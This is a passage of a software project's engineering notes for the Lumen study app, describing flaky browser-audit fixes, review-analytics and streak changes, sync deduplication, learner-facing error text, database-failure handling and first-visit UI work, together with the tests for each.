- install route screens 697,565 bytes in 42 files (main 695,105), of which
  the ReviewCenter chunk is 55,313 bytes (main 52,853);
- warm tools unchanged at 304,647 bytes.

Gate on the branch (rebased onto bb2467f, Node 26.12.1): `npm run check`
passed (`audit:ai` 637/637; `audit:ai-eval` 27 cases, hit@1 0.913).
The full `npm run check:browser` passed all 14 suites on the first attempt,
with no retries, in 45 minutes. It ran at a load average of 2 to 8, beside
another gate, which slowed `audio` (960 s) and `review` (769 s). `responsive`
took 141 s, with 500 checks and 378 controls, and `a11y` 79 s, with 132 axe
runs and 10 states.

## Flaky browser audits on 2026-10-26: a facet chip clicked after it was replaced (#200)

`audit:workflow` failed "clicking a facet chip did not focus its Part" on
PR #202's first CI attempt (run 39945231427) and in 2 of 20 local runs with
`LUMEN_BROWSER_RETRIES=0`. The check types "gradients" into the Library
search. It waits until the grid mentions "gradient" and `.library-facets`
exists, then reads the first facet chip and clicks it with `page.$eval`.

The Library keeps the last result set on screen until the newest search
returns, and it rebuilds the facet chips each time a set lands. While
"gradients" was typed, the chips were rebuilt six or seven times. The first
chip was Part 1 for the "g" and "grad" sets but Part 2 for the final set,
which has no Part 1. Every wait before the click was already met by an
earlier prefix's set.

In puppeteer-core 25.8.0, `page.$eval` is two round trips: `$()` returns a
handle, and then `evaluate()` runs. When the final set landed between the
two, React removed the Part 1 button. The click fired on a detached node
that React's root listener never sees, so the filter stayed "All".

A scratch probe pinned that state. The worker's "g" results landed and
later result sets were held for 1.5 s. The audit's `$eval` click then waited
between its two round trips until the chips re-rendered.

- The old path failed 3 of 3. A second run failed 2 of 3: its passing
  iteration pinned the metadata-only set, whose first chip (Part 7) the
  final set keeps.
- Each failure clicked a "Part 1 9" chip that was no longer connected.

The check now finds, reads and clicks the chip in one page task. It waits
with `pollValue` until the active filter is exactly that chip's Part, and
asserts it. Before, any active chip other than "All" passed. In the probe,
the new path passed 6 of 6, clicking both before and after the final set
landed. A real tap is hit-tested when it happens, so the app needs no
change.

The first 20-run block on that fix stopped at run 10, on the next click in
the same audit: "Waiting for selector `.reader-view` failed" after the
Library card click that opens the uploaded note. It was the same race on
the result grid:

- After Clear, the Library lists every document, so the wait for "Uploaded
  Persistence Proof" in the grid passed before the typed search landed.
- `page.$eval` then found the first card of an earlier prefix's set ("AI/ML
  Curriculum Navigator", sorted by title). It clicked that card a round trip
  later, after the final set had removed it.
- A click that did land on that card would have opened the wrong lecture.

With the upload seeded and the "U" set pinned, the old path clicked a
detached card and opened no reader in 2 of 3 runs. The check now opens the
card titled "Uploaded Persistence Proof" in one page task and waits until
the reader's heading is that note's. The probe opened it 3 of 3 times.

The outline-sheet case (g) that the issue names ("Jump to second behind the
outline sheet") was not reproduced:

- 24 runs of its steps at 4× CPU throttling all opened the sheet, and no CI
  run since #150 shows its message.
- The same runs showed that `goto` between hash routes is a same-document
  navigation, so case (g) runs on the page that case (f) left.
- The #150 diagnostic, which names what the tap hit, stays in place.

Not changed here: the plural-folding wait just above the facets cannot
fail, because the grid already mentions "gradient" when the query is empty.

Gate before the rebase, on main bb2467f (Node 26.12.1). `npm run check`
passed on 05ebc79, with the entry at 623,753 bytes and the install route
screens at 695,105 bytes in 42 files, both as on main.

The full `npm run check:browser` passed all 14 suites on 05ebc79. At a load
average of about 14, `review` printed its pass and then sat idle in teardown
for 11 minutes, with no Chrome left and no socket open. It was stopped by its
PID and passed its retry. Run alone with `LUMEN_BROWSER_RETRIES=0`, it passed
in 47 s.

The 20-run proof held one gate slot, and one `npm run build` loop ran in a
separate checkout of main as load. On 05ebc79, runs 1 to 9 passed and run 10
failed at the card click, which is fixed above. On f5446fd, which has both
fixes, 20 consecutive runs with `LUMEN_BROWSER_RETRIES=0` passed, each in 45
to 48 s, at load averages from 5 to 18, with no retries.

The branch was then rebased onto main 28b9009 (#149's review changes), with
conflicts only in these notes. After the rebase, `npm run check` passed with
`audit:ai` 637/637, the entry at 623,762 bytes and the install route screens
at 697,565 bytes in 42 files, both as on main.

In the full `npm run check:browser`, 12 suites passed on the first attempt
and `visual` passed on its retry. At a load average of about 10, `annotations`
failed both attempts with "selection tools are off-screen or under the bottom
nav": the toolbar sat at 775–835 px and the bottom nav at 805 px.

Run alone with `LUMEN_BROWSER_RETRIES=0`, `annotations` passed on the branch
and on a build of main 28b9009, and `visual` passed on the branch. This branch
changes neither suite nor any app file, so the annotation failure under load
is a separate flake.

## Bugs reproduced on 2026-10-26: recall percentages count Crunch, first and same-day grades (#151)

Against main (1a20c29), `reviewAnalytics` (`src/lib/review.js`) counted every
attempt in each window, and a retained attempt was any rating other than
Again. Running the new tests against it, and a read-only probe that logs their
assertions' actual values, showed:

- The issue's fixture reads 66% over 35 attempts, where it should read 80% of
  10. The fixture is:
  - 10 scheduled reviews, 2 of them Again;
  - both failures re-passed 10 minutes later;
  - 3 new cards' first grades;
  - 20 Extra practice ("Crunch") grades, 10 of them Again.
- Each kind alone, on top of the 10 scheduled reviews (80% of 10):
  - Crunch: 60% of 30.
  - First grades: 85% of 13.
  - Same-day re-grades: 83% of 12. This is the issue's example, where the
    honest figure is 80% of 10.
- The same card graded on two devices the same day counted twice.
- With only excluded attempts (Crunch, first grades, re-grades), main showed a
  blended 60% where nothing should show.
- The tiles showed a bare percentage, with no sample size.
- A layout bug on main: with any graded review, at 320×568 the 12-week
  trend's chart ended 22 px outside its article and the page scrolled to
  326 px. `audit:responsive` seeds no attempts, so it never saw this.

What changed:

- **One rule, used by every recall figure** (7-day, 30-day and 12-week
  trend). An attempt counts when all of these hold:
  - `sessionKind === "review"`;
  - `crunch` is false;
  - `previousIntervalDays >= 1`, so the card was in review. A new card's first
    grade stores 0 and a learning step stores under a day. A legacy attempt
    has no interval, and the normalizer stores 0 for it;
  - it is the card's first such attempt that local day (`localDayKey`).

  Recall is the share of counted attempts not rated Again. It stays a single
  pass, with a Set of `reviewItemId|day`. Attempts are stored oldest first, so
  "first" is the first in the list. Median answer time and the streak still
  use every attempt.
- **The return shape.**
  - Two new numbers, `scheduledReviews7` and `scheduledReviews30`.
  - `streak` is unchanged (#152 replaces it next).
  - `retentionTrend` entries keep `{ count, percent }`, where `count` now
    counts scheduled reviews.
- **The Review center.**
  - The 30-day tile reads the value, "30-day recall", "N scheduled reviews"
    ("1 scheduled review"; "0 scheduled reviews" beside "—") and, with
    Adaptive (FSRS) on, "Target N%". The target follows the Retention picker
    and the workload planner.
  - The 7-day tile adds its count the same way.
  - The 12-week trend's spoken label reads "Twelve-week recall on scheduled
    reviews, oldest first: …", then each week as "80% of 10 scheduled
    reviews" or "no scheduled reviews". Its bar titles read "This week: 80%
    recalled over 10 scheduled reviews" or "…: no scheduled reviews". Its
    empty state reads "Your weekly recall trend appears after your first
    scheduled reviews."
- **Layout** (theme tokens only).
  - Above 900 px the 30-day icon spans every text row.
  - The 7-day icon keeps its size. On the branch's first build it was
    squeezed from 18 to 14 px at 320 px.
  - At 320 px the trend's chart drops below its heading, and only there.
  - A word wider than its column may break inside the two recall tiles, as a
    last resort at 200% text. On the first build, at 1024×768 with 200% text
    the 30-day icon had collapsed to 0 px and "scheduled" stuck 9 px out of
    the 7-day tile; both now fit.
- **Persisted data:** no new field, so the `db.js` normalizer, the backup
  fixture and `profileSync` are unchanged.

How each is now checked (each fails on main first, except the median guard):

- **`src/lib/review.test.mjs`:** 10 new tests. On main, 9 fail with the
  figures above; the median guard passes by design. They cover:
  - the issue's fixture;
  - Crunch, including attempts flagged by only one of `crunch` and
    `sessionKind`;
  - a new card's first grade, and a same-day re-grade (one test each);
  - first-per-local-day, including two devices before a sync;
  - the local day in New York against UTC;
  - legacy attempts and learning steps (exactly 1 day counts);
  - only excluded attempts give null recall with 0 scheduled reviews;
  - the 7- and 30-day windows and the trend, by hand count;
  - the median guard: answer time still uses every attempt.
- **`src/lib/review.scale.test.mjs`:** 50,000 attempts with realistic fields
  (Extra practice, first grades, steps, legacy attempts and two grades per
  card per day). Its hand counts are 5,000 scheduled reviews in 7 days and
  19,375 in 30, checked against an oracle. `reviewAnalytics` takes about 165
  to 190 ms (limit 4,000 ms). On main it fails at `scheduledReviews7`
  (undefined).
- **`scripts/unit_audit.mjs`:** the trend block now holds attempts with the
  stored fields, plus excluded attempts beside them. On main it fails at
  `trend[11].percent`, which reads 80 where the audit expects 50. Its earlier
  assertions on the weekly buckets keep their values, and it gains two checks:
  - the 7- and 30-day figures read 50% of 2 and 75% of 4 (`retention7`,
    `scheduledReviews7`, `retention30` and `scheduledReviews30` are
    `[50, 2, 75, 4]`);
  - a legacy attempt run through the real normalizer, which stores a missing
    interval as 0, is left out (`scheduledReviews30` is 0).
- **`scripts/review_audit.mjs`:**
  - **Line 329, changed on purpose.** After a new card's first Good, the
    30-day tile reads "—" and "0 scheduled reviews". It read "100%" on main,
    which counted the first grade; it changed on purpose because a first grade
    is not recall.
  - **The seeded fixture.** In Classic both tiles read 80% and "10 scheduled
    reviews" with no target, and the trend's label ends "80% of 10 scheduled
    reviews".
  - **A real grade counts; Extra practice does not.** A real scheduled grade
    makes it 82% of 11, and an Extra practice grade leaves it there (37
    attempts stored).
  - **Adaptive.** The 30-day tile shows "Target 90%", which becomes 85%
    through the Retention picker and 95% through the workload planner.
    Switching to Classic removes it. The tile's lines read value, name,
    count and target, top to bottom.
  - **Fit.** The tiles and the trend are measured at 393×852 and 320×568, and
    at 200% text at 360×800, 320×568 and 1024×768, in Paper, Night and
    Contrast.
- **`scripts/a11y_audit.mjs`:** a new `review-recall` state (Adaptive with two
  scheduled reviews) is scanned in Paper, Night and Contrast at 393×852 and
  1280×800 (138 axe runs in all, empty allowlist). It also runs the fit check
  and checks where the 30-day tile puts its lines: above 900 px in one column
  beside the icon, and at 900 px and below centred, icon included.
- **`scripts/recall_fit.mjs`** is the fit check both audits share, as
  `scripts/select_contract.mjs` is for selects. It reports anything that
  leaves its article by more than 1 px, text wider than its box, an icon
  squeezed narrower than it is drawn, and a page wider than its layout
  viewport.
- **On the pre-change UI** `audit:review` fails at the first-grade check (no
  `.review-recall-tile`), and `audit:a11y` reports "the state could not be
  scanned" 6 times (3 themes × 2 viewports).

Assertions changed on purpose:

- `review_audit`'s line 329: after a new card's first Good it expected "100%"
  on the stat grid, and it now expects "—" and "0 scheduled reviews".

Found and not fixed here:

- At 200% text, the 7-day forecast's weekday ticks clip by 3 to 5 px
  (pre-existing).
- The trend's "12 wk / Now" row is 112 px wide under a 188 px chart
  (pre-existing).
- At 1024×768 with 200% text, the hero buttons clip on main (pre-existing).

Budgets (`npm run size` on df7848d):

- entry 623,762 of 750,000 bytes (headroom 126,238), unchanged from main;
- install route screens 698,082 of 900,000 bytes (headroom 201,918), 517
  bytes more than main's 697,565.

Gate on the branch (df7848d, Node 26): `npm run check` passed (notes, unit,
scale, storage, backup-memory, `audit:ai` 647/647, ai-eval and app). The full
`npm run check:browser` passed all 14 suites on the first attempt, with no
"Passed only on retry" (workflow, audio, review, annotations, sync, visual,
controls, ai-ui, phone-ai-ui, mermaid, chunks, storage-blocked, responsive
and a11y).

## Flaky browser audits on 2026-12-21: a board control hit-tested mid-transition

Since `ubuntu-latest` moved from ubuntu-24.04 (Chrome 155.0.8059.39) to
ubuntu-26.04 (Chrome 159.0.8154.58), `audit:responsive` failed both attempts
on every CI run: PR #214's run 50808730800 and main's run 50817989285. Each
time, `[aria-label="Plain background"]` was the only unreachable control, on
`phone-keyboard` (390×360). The failure screenshot showed the button on screen
and uncovered. The full audit passed on macOS with Chrome 159.0.8154.110 and
in an Ubuntu 26.04 container with Chrome 159.0.8154.112. The `phone-keyboard`
case alone passed in that container with Chrome for Testing 159.0.8154.59 and
the runner's own 159.0.8154.58. In the container, every `phone-keyboard`
surface had the same bounds as on CI.

The audit emulates `prefers-reduced-motion: reduce`. The app's reduced-motion
rule sets `transition-duration: 0.01ms !important` on every element, and the
default `transition-property` is `all`. So every property change becomes a
0.01 ms transition, which keeps its old value until the frame after it
starts. Opening a compact board's page panel starts two of them:

- the page bar's `z-index`, from 5 to 8 (the `:has()` rule that lifts the bar
  holding an open panel);
- the panel's `max-height`, from the stylesheet's 206 px to the 217 px that
  `fit()` sets.

`reach()` scrolled the control into view, waited one animation frame and
hit-tested. When that frame was the transitions' first, the bar was still at
z-index 5, under the board header (6). The topmost element at Plain's centre
was then the header's Export button. The screenshot is taken after the hit
test, once both transitions had ended, so it could not show this.

Why the runner's hit test lands on that first frame every run, when the
other environments did not, is not established. The containers ran the
amd64 build under emulation with Node 22, so they do not separate the Chrome
build from the runner's speed. The fix does not depend on it: the audit now
waits for the state it reads.

Run 50826318780 recorded the runner's state. It ran f770cdb, a temporary
diagnostic that left the check unchanged and, only on a miss, logged the
element stack, the panel and the running animations. Both attempts read the
same:

- the hit was `button.board-export-toggle`, inside `header.board-header`
  (z-index 6);
- the bar's computed z-index was 5, and the panel's computed `max-height` was
  206 px against an inline 217 px;
- `z-index on div.board-pagebar` and `max-height on #board-page-panel` were
  among the running animations;
- 16 ms (one frame) later, the same point hit Plain.

A scratch probe (not committed) pinned that frame with a layout read in the
same task as the scroll:

- Main's audit failed 3 of 3, with Plain the only unreachable control.
- The fixed audit passed 3 of 3.
- With a fixed-position cover over Plain, the fixed audit still failed and
  named `div.audit-cover`.
- Without reduced-motion emulation, no transition starts, and the bar's
  z-index and the panel's height are final on the first read.

`reach()` now waits with `settled` (`scripts/audit_waits.mjs`, #138) until no
transition or animation has run for three frames, and then hit-tests. The
wait throws a named error if the page never settles. An unreachable control
now also records what its centre hit. A learner cannot hit this: the settled
panel paints above the header, and the transitions last one or two frames. No
app change.

Locally (macOS, Chrome 159.0.8154.110, Node 26.13.1), the full responsive
audit passed with 500 checks and 378 controls, none unreachable. It took
165 s against main's 141 s. `audit:a11y` (138 axe runs, 625 structural checks)
and `audit:unit` passed.

## Bugs reproduced on 2026-12-22: diagrams cut off, enlarged and faint

Chrome, 390, 768, 1024 and 1440 px, Paper and Night, all 79 lecture diagrams.

- **Wide diagrams were cut off at the right edge.** A diagram keeps at least
  72% of its natural width so its labels stay readable, and long `flowchart LR`
  chains are up to 3,632 px wide. 56 of the 79 scrolled sideways in the 606 px
  desktop column (74 at 390 px). A flowchart that does not fit is now drawn
  again in a compact form (shorter label lines, or only tighter spacing where
  those would split a word), then compact along the other axis, and again when
  the width changes. None scroll at 768 px and wider; 24 still scroll at 390 px.
- **Narrow diagrams were enlarged.** A 430 px floor won over Mermaid's own
  maximum width: the transformer block diagram was drawn 1.63 times its size,
  1,408 px tall. The floor is gone.
- **Teaching mode's labels and arrows were faint.** It asks Mermaid for the
  dark theme, but the diagram's frame took the app theme's Paper surface.
  Teaching mode's diagram frames now use the Night tokens.

Desktop diagrams taller than 800 px fell from 9 to 7. Teaching mode's card
still scrolls for a tall diagram.

Unit tests cover the sizing rule and the layout choice. `audit:mermaid` checks
a narrow diagram, teaching mode's contrast and a wide flowchart across a
resize; each check failed with its fix removed.

## Bug reproduced on 2026-12-22: one review counted twice after a sync (#195)

Two devices grade the same card between syncs, then each imports the other's
file. The first import replays both grades in time order and rewrites the later
attempt's intervals and undo snapshot. The second device still holds that
attempt as it was first saved, and its baseline has neither, so the merge took
the two copies for two attempts that share an ID. It kept both, the second as
`sync-conflict-…`, and replayed the grade twice.

Copies of an attempt with the same ID, card, time and grade are now one event.
The merge keeps the copy that knows its schedule rule, and otherwise the one
whose text sorts first, so every device picks the same one. Attempts that share
an ID but differ in card, time or grade are still both kept.

Unit tests in `profileSync.test.mjs` cover the file swap, a copy without its
rule, copies that both changed since the baseline, and the collisions. A
duplicate already saved by an earlier sync is not removed: it has its own ID.

## Bugs reproduced on 2026-12-22: the streak tile resets after one rest day (#152)

With reviews on 12 days in a row, a rest day yesterday and a review today, the
Review center on main (c43c9f5) showed a flame, "1 day" and "Current streak".
Before today's review it showed 0. PLAN-002 rules out punitive streak loss.

- The tile now reads "6 of the last 7 · 13 of the last 30" and "Active days",
  with a calendar icon. A screen reader gets "Active review days: 6 of the last
  7, 13 of the last 30" in place of the two lines.
- `reviewAnalytics` returns `activeDays7` and `activeDays30` in place of
  `streak`. A day counts once when it has any graded attempt, Extra practice
  included. The windows are today and the 6 or 29 local days before it.
- Days are counted on the calendar. The old loop stepped back 24 hours at a
  time, which skips the 23-hour day just after midnight and repeats the
  25-hour day just before it.

How it is checked, each failing on main first:

- `src/lib/review.test.mjs`: the learner above, both window edges, one count
  per day, New York against UTC, and both daylight-saving changes.
- `src/lib/review.scale.test.mjs`: 40 days in a row read 7 and 30. This line
  asserted `streak === 40` and changed on purpose.
- `scripts/unit_audit.mjs`: the trend fixture's days read 3 and 5.
- `scripts/review_audit.mjs`: the tile on the learner above, no flame or streak
  in the section, the spoken sentence, a review today adding a day once, and
  the fit with the #151 tiles at every size and theme.
- `scripts/recall_fit.mjs` now measures this tile as well, so `audit:a11y`'s
  `review-recall` state covers it. It skips `.visually-hidden` text, which is
  clipped on purpose.

`npm run check` and the `review`, `a11y` and `responsive` suites pass. Each window edge, the future-day guard and the local time zone were broken once in the code to see a unit test fail.

## Bugs reproduced on 2026-12-22: mistake hints are never shown or exported (#153)

On main (c43c9f5), logging a mistake with the hints "chain rule first, watch
the indices" stored both. The notebook card, the Markdown export and the
corrective review never showed them.

- **Notebook.** The card lists "Your hints" between the prompt and Expected.
- **Export.** Each entry with hints has a "- Hints: …" line. The other lines
  are the same as before.
- **Review session.** A card linked to an open mistake with hints has a "Show
  hint (1 of 2)" button between Skip until tomorrow and Show answer. Each press
  shows one more hint below the prompt, as plain text, and the status line speaks it
  ("Hint 1 of 2: chain rule first"). Shown hints stay above the answer. After
  the last hint the button goes and focus moves to Show answer. Once the
  mistake is corrected the card offers no hint, until failing it reopens the
  mistake.
- **Space** shows the answer from anywhere on the card, the hint button
  included, as it already did on Skip until tomorrow. Enter presses the hint button.

How it is checked, each failing on main first:

- `src/lib/mistakes.test.mjs`: the whole exported document, and which mistake
  offers a card its hints. On main the file does not load: neither export
  exists.
- `scripts/review_audit.mjs`: the hints of the logged mistake on its card and
  in the downloaded export; then, in a fresh profile, a corrective review by
  keyboard, what the status line says, 44 px buttons and the fit in every
  theme at 393×852 and 320×568, and at 200% text at 360×800 and 320×568. A
  corrected mistake's card has no button, and a grade and an undo each hide
  the hints shown.
- `scripts/a11y_audit.mjs`: the `review-hint` state, one hint shown and one
  left, runs axe in every theme at 393×852 and 1280×800.
- `scripts/responsive_audit.mjs`: the due card has an open mistake whose first
  hint is one 155-letter word; the `review-hint` surface runs at all 11 sizes.

`npm run check` and the `review`, `a11y` and `responsive` suites pass.

## Bugs reproduced on 2026-12-22: old steps pass a spent review limit (#206)

With the daily review limit spent, every due learning step still entered the
queue, also one from an earlier day. A learner who left ten failed cards last
night saw all ten on top of the next day's limit. And a step graded past the
limit made the hero read "21/20 reviews".

- A step passes a spent limit only when its last grade was today, in the
  learner's time zone. One carried over takes a review slot like any due
  review, and waits for tomorrow when none is left. A card without a date for
  its last grade waits too.
- The hero reads "20/20 reviews · 1 past the limit". The stored counts are
  unchanged.

`src/lib/review.test.mjs` covers both rules, New York against UTC just after
midnight, and the undated card; the queue case fails on main. Scenario C of
`scripts/review_audit.mjs` checks the hero's text, which reads 21/20 on main,
and still pins that a card failed on the last allowed review comes back ten
minutes later (#149). Not covered: a carried-over step shown early with Retry
now, within 20 minutes of its time, still passes the limit.

## Bug reproduced on 2026-12-22: a card you recalled is called one to retry (#207)

With the Adaptive scheduler a new card rated Hard or Good waits out a
10-minute learning step. When it was the session's last card, the session said
"1 card to retry", though the learner had recalled it.

"To retry" now names only cards whose latest grade was Again. The others are
"coming back": "1 card coming back · due in 10 min", or "1 card to retry, 1
coming back · next due in 10 min" when both wait. The session header and the
spoken outcome use the same words. The buttons keep their names. Classic only
sets a step after Again, so nothing changes there.

`src/lib/review.test.mjs` covers the wording, a card failed and then recalled
(and the reverse), and a card with no stored grade, which is not called one to
retry. A new scenario in `scripts/review_audit.mjs` rates new Adaptive cards
Good, Again and both, and reads the title, the header and the status line.

## Bug reproduced on 2026-12-22: rating buttons do not say their interval (#198)

The rating buttons show when a card comes back ("12 days · 3"), but their
accessible names were "Rate Again" to "Rate Easy". A VoiceOver user heard the
interval only after grading.

Each name now carries it with the unit written out: "Good, next review in 12
days", "Again, next review in 10 minutes". It is built from the text the button
shows, so the two cannot disagree. What the buttons show is unchanged, and the
shortcut's digit stays out of the name.

`src/lib/review.test.mjs` covers every unit, singular and plural. A new
scenario in `scripts/review_audit.mjs` compares the four computed names with
the four buttons in Classic and Adaptive, in a normal review and in Extra
practice. `docs/DEVICE_TESTING.md` has the VoiceOver step, not yet run on a
device.

## Bug reproduced on 2026-12-23: toasts and status lines show the browser's error text (#204)

Toasts, dialogs and settings printed `error.message` whatever had failed. A
learner could read "Failed to fetch dynamically imported module: https://…"
or a TypeError's text, and the device-evidence speech check stored it.

An error Lumen wrote for a learner carries a text code such as
`WRONG_PASSWORD`; a browser's never does. `learnerErrorText()` in
`src/lib/learnerError.js` shows the message of the first kind and, for
anything else, a plain sentence for the action that failed. A full disk and an
unreadable file have their own sentences. Every place that showed a caught
error now uses it. The error screen's Technical detail and the speech check
name the error ("TypeError"); the full error is in the browser's console.

A message the Lumen server sends (a refused pairing code, a tutor error) is
still shown as it is: the server writes it for the learner.

`src/lib/learnerError.test.mjs` covers every error class, the browser's errors
and odd values, and scans the app's source: on main it reports 16 files. A new
scenario in `scripts/workflow_audit.mjs` plants a browser sentence in a failed
pairing link and a failed speech check, and looks for it on the page and in
the announcement.

## Saved work and a database that fails, checked on 2026-12-31

Study data lives in IndexedDB. A browser can fail to read or write it for a
moment. Before this change a failed read at the start looked like a first visit,
and the empty workspace could then be stored over the real one. A note typed
during a failure was removed by the next save that worked.

**What happens now.** A change the database does not take waits in a reserve
store (localStorage) with the version it was built on, and is joined with the
stored record as soon as the database answers. Where Lumen knows that something
is stored but can't read it, it says "Your saved work could not be read. Nothing
was changed." and offers "Try again", at the start and in place of a whiteboard.
A sync file, a sync import and a restore stop with that sentence. A backup made
during a failure uses what the tab read last, and is refused if that lacks a
record. A change that neither store takes stays on the screen. Lumen saves it
again after 5 seconds, then every 30, and when the tab comes back or the network
returns. That goes for a deletion too, and for a drawing on the board of a note
that is not stored yet. A database that doesn't answer is given 8 seconds. The
whiteboard saves what is on it when its turn comes, and a board that was left is
saved with its own last drawing. A drawing that is not saved stays in the tab when
its board is left: Lumen saves it again by itself, shows it when the board is
opened again, and doesn't call it saved in Settings. If the notes are stored before
it, Lumen says that a drawing is still waiting. A backup, a sync file and the
recovery file before a restore hold it, on the screen or left. A reset, a restore
or the deletion of its note ends it. If two texts of one note are joined, the
learner is told so once, after both are stored.

**What is checked.** `src/lib/db.test.mjs` runs several tabs on one simulated
browser (`scripts/simulated_storage.mjs`) whose database fails in several ways, for
one step or for good, and compares ids, texts and review dates after a fresh
start. `src/lib/saveRetry.test.mjs` covers the new tries, `src/lib/boardSaver.test.mjs`
the order of whiteboard saves while one gets no answer (a line undone, a line
moved, a board left), and drawings neither store took: opened again, stored later,
in a backup, and ended by a reset, a restore or a deletion. In Chrome,
`audit:storage-blocked` stores a profile and a board and lets the database fail at
the start, in the middle of a visit, and together with the reserve store, at 390
and 1440 px; and at 1440 px a line undone while its save hangs, a board left
meanwhile, the board of a note not stored yet, a deletion neither store took,
two texts of one note, notes and a drawing stored one after the other, words typed
while a slow save runs, a second failure in one visit, a drawing neither store
took (in a backup made over its board and after leaving it), such a drawing with a sync file, a restore and a
reset, and a sync file imported right after a failure. `audit:sync` deletes a document while something else is
changed.

**Known and not covered.**

- If another tab saved in the meantime, something you deleted during a failure
  can come back, and a board object that both tabs changed is there twice. It can
  also come back if the reserve store took a change and is full or blocked by the
  time the database works again.
  A setting you put back to its default can return to its earlier value.
- If both tabs changed the same note, one text stays in its place and the other
  becomes a document called "Recovered personal note conflict". That can also
  happen when the other tab changed something else, and the text in the note's
  place can then be the older one. Nothing is lost, and Lumen says where the
  other text is.
- Tabs can run in separate processes, and localStorage has no lock across them.
  Lumen looks at the reserve store once more right before it writes. If two tabs
  write there at the same instant during a failure, one waiting change can still
  overwrite the other.
- A save that the database finishes just after its 8 seconds counts as failed,
  although it is stored. If you typed on in the same note meanwhile, its older
  text can come back as a second version, as if from another tab.
- A tab that still runs the previous version of Lumen while the database fails
  can erase a waiting change unread.
- The last half second of typing before a tab is closed can be lost during a
  failure, and up to 8 seconds of it while the database gives no answer. So can a
  change that neither store took, when its tab is closed. That goes for a drawing
  too, on the screen or on a board that was left.
- If a tab is closed before the board of a deleted document could be removed, that
  board stays in the database.
- If the first read fails, the record list is missing too and the stored work was
  once reset or restored, what was typed in that visit is dropped.
- A backup made during a failure can lack what another tab saved after this tab
  last read it.
- Real Safari was not tested. The failures are simulated.

## A first visit, checked on 2026-12-30

Opened with a new profile at 320, 390 and 1440 px, main (8b5f622) showed texts
and titles cut off, and zeros where a new visitor has nothing to count yet.

**Card texts are whole sentences.** The text under a title was the first 220
characters of a paragraph: 75 of 143 ended in the middle of a sentence and four
were pieces of a table. `describeMarkdown()` in `src/lib/contentDescription.js`
now takes the first paragraph of prose and keeps whole sentences up to 160
characters. A first sentence longer than 240 is cut at a word and ends in "…";
four lectures have one. The index generator uses this rule. A learner's own note
follows it too when it has a paragraph of prose; a note that is only a list, a
quote, a table or a formula shows its own first words within the same lengths
(`describeNote()`), and one without words shows no text.
`src/lib/contentDescription.test.mjs` covers both, runs the rule over all 143
documents and compares the committed index with it. `audit:visual` uploads three
notes and reads their cards in the library and on Home. The full-text search
file did not change.

**A copy without an AI server says so.** On a static host the AI Tutor tab
opened on a red line above a question box that could not answer, and asked for
the AI configuration again every ten seconds. The host's answer (a 404, or its
own page) now counts as "no AI server on this copy": a neutral line and a card
that offers On-device Lite. An open page doesn't ask again by itself. Coming
back to the tab or to the network asks once the last answer is more than a
minute old, and the card stays until the new answer is in. "Check again" asks at
once. A 500 or 503, a timeout, a lost connection and an offline installed app
stay an error with "Check again" and the automatic retry. The line is neutral on
a server with AI switched off too. `src/lib/aiClient.test.mjs` covers 5 answers
that mean no server, 10 failures that don't, and when coming back asks again.
`LUMEN_AI_UI_CASES=no-server npm run audit:ai-ui` runs the browser cases alone;
they leave the tab and come back within a minute and after one.

**Titles wrap instead of being cut.** Home's list of Parts, the menu, the
library's cards, the reader's bar, its previous and next buttons and the
whiteboard's header ended long titles in "…": at 390 px that was every Part on
Home. Titles now wrap and their row grows. Home's list drops "Part 1 — " beside
the number 01. On a phone the reader's bar says "Part 1 · Chapter 1", with the
Part's full title in the tooltip. The number comes from the lecture's own title:
tracks and the appendix read "Part 10 · Track 2" and "Part 1 · Appendix", and a
lecture whose title has neither reads "Part 12" alone.
`src/lib/lectureLabel.test.mjs` checks all 116. Library descriptions show four
lines instead of three. On a phone's whiteboard the title stands above the
buttons when large text leaves it no room. There a title that needs more than
six lines, or more than 18% of the screen's height, scrolls in its place: by
touch and, as a Tab stop, with the keyboard. A screen reader gets all of it.
`audit:visual` measures these titles at 320, 390 and 1440 px, and at 320 px with
200% text, and checks that nothing scrolls sideways and that each stays in its
row. With a title of 180 characters, the most Lumen keeps, it checks that a
finger and the End key reach the last word and that the whiteboard keeps 120 px
to draw on, on a phone 667 px tall too.

**Home fits somebody who has not started.** A new profile showed a card of
zeros, a 0% ring, "0 due cards", "0 open mistakes" and 23 rows that listed what
was missing, then eight of the Parts a second time. Until something is read,
noted or bookmarked, the card beside "Up next" now says what is inside:
chapters, Parts, reading time, no account, notes saved on this device. After
that it is the Study pulse, with only the rows above zero. The ring appears
above 0%, and the two review tiles once there has been a card or a mistake.
One list of all Parts, above the curriculum map, replaces the mastery list and
the eight tiles. A title opens its Part. A Part with progress, cards or a
readiness check shows what it showed before. The numbers come from the content
index (`src/lib/homeSummary.js`, with its own test). `audit:visual` looks for
bare zeros and reads Home with nothing started, one chapter read, a chapter at
40% and one card; `audit:controls` opens Parts from the list by touch and
keyboard.

**The tutor opens on what works here.** A first visitor to a copy without an AI
server was met by the card that says so, one press away from On-device Lite. The
tutor now opens on On-device Lite there, once the server's address has answered
that nothing is behind it, and takes along what has been typed, its mode, the
focus and the cursor. The question moves: it leaves the Mac tutor's draft and
goes below an unsent one that On-device Lite still keeps for this tab. The tutor
never writes that choice down: an engine the learner picked stays, Mac local
with its card included, and so does Mac local after a 500, a 503 or no answer. A
question longer than On-device Lite's box takes stays where it is.
`src/lib/tutorEngine.test.mjs` covers the choice;
`LUMEN_AI_UI_CASES=no-server npm run audit:ai-ui` covers the switch on three
kinds of hosts, typing while the check runs, and a browser without storage.

The box keeps the learner's own words. An excerpt from "Ask AI" or a prepared
question that nobody edited makes way for the next one; anything else stays
above it. Nothing is cut to make room: if both don't fit, the box stays as it is
and a notice says so. An excerpt too long for the empty box ends at a word, and
a notice says that too. `src/lib/liteDraft.test.mjs` covers these rules, and the
cases without a model cover them in the page, after leaving and a reload too.

**A question finds passages without a model.** On-device Lite could not do
anything before its 710 MB download. Its button now reads "Find in lessons"
until a model is loaded, also while one downloads: it searches the lessons and
the learner's own notes on the device and shows up to four passages, word for
word, the first one open, as the lesson page draws them. A turn of passages has
none of an answer's controls and never reaches the model as conversation. On 32
questions, 16 of them not looked at while choosing the order, 85 of the 125
passages shown fit the question, and the first one did for 26. An index or a
lesson that can't be loaded is not called "no match": the message offers a
reload, because a browser keeps a failed download until then, and the question
is still in the box afterwards, above what was typed since. Ending a search
never ends a download. With a model the button names what it does ("Make a
quiz"). A code block longer than a passage is closed at the cut and opened again
in the next one, so that a long note shows its code as code, also in a list; the
passages of the built-in lessons stayed the same.
`src/lib/lessonPassages.test.mjs` covers the choice of passages;
`src/lib/libraryRetrieval.test.mjs` draws them as the page does and compares
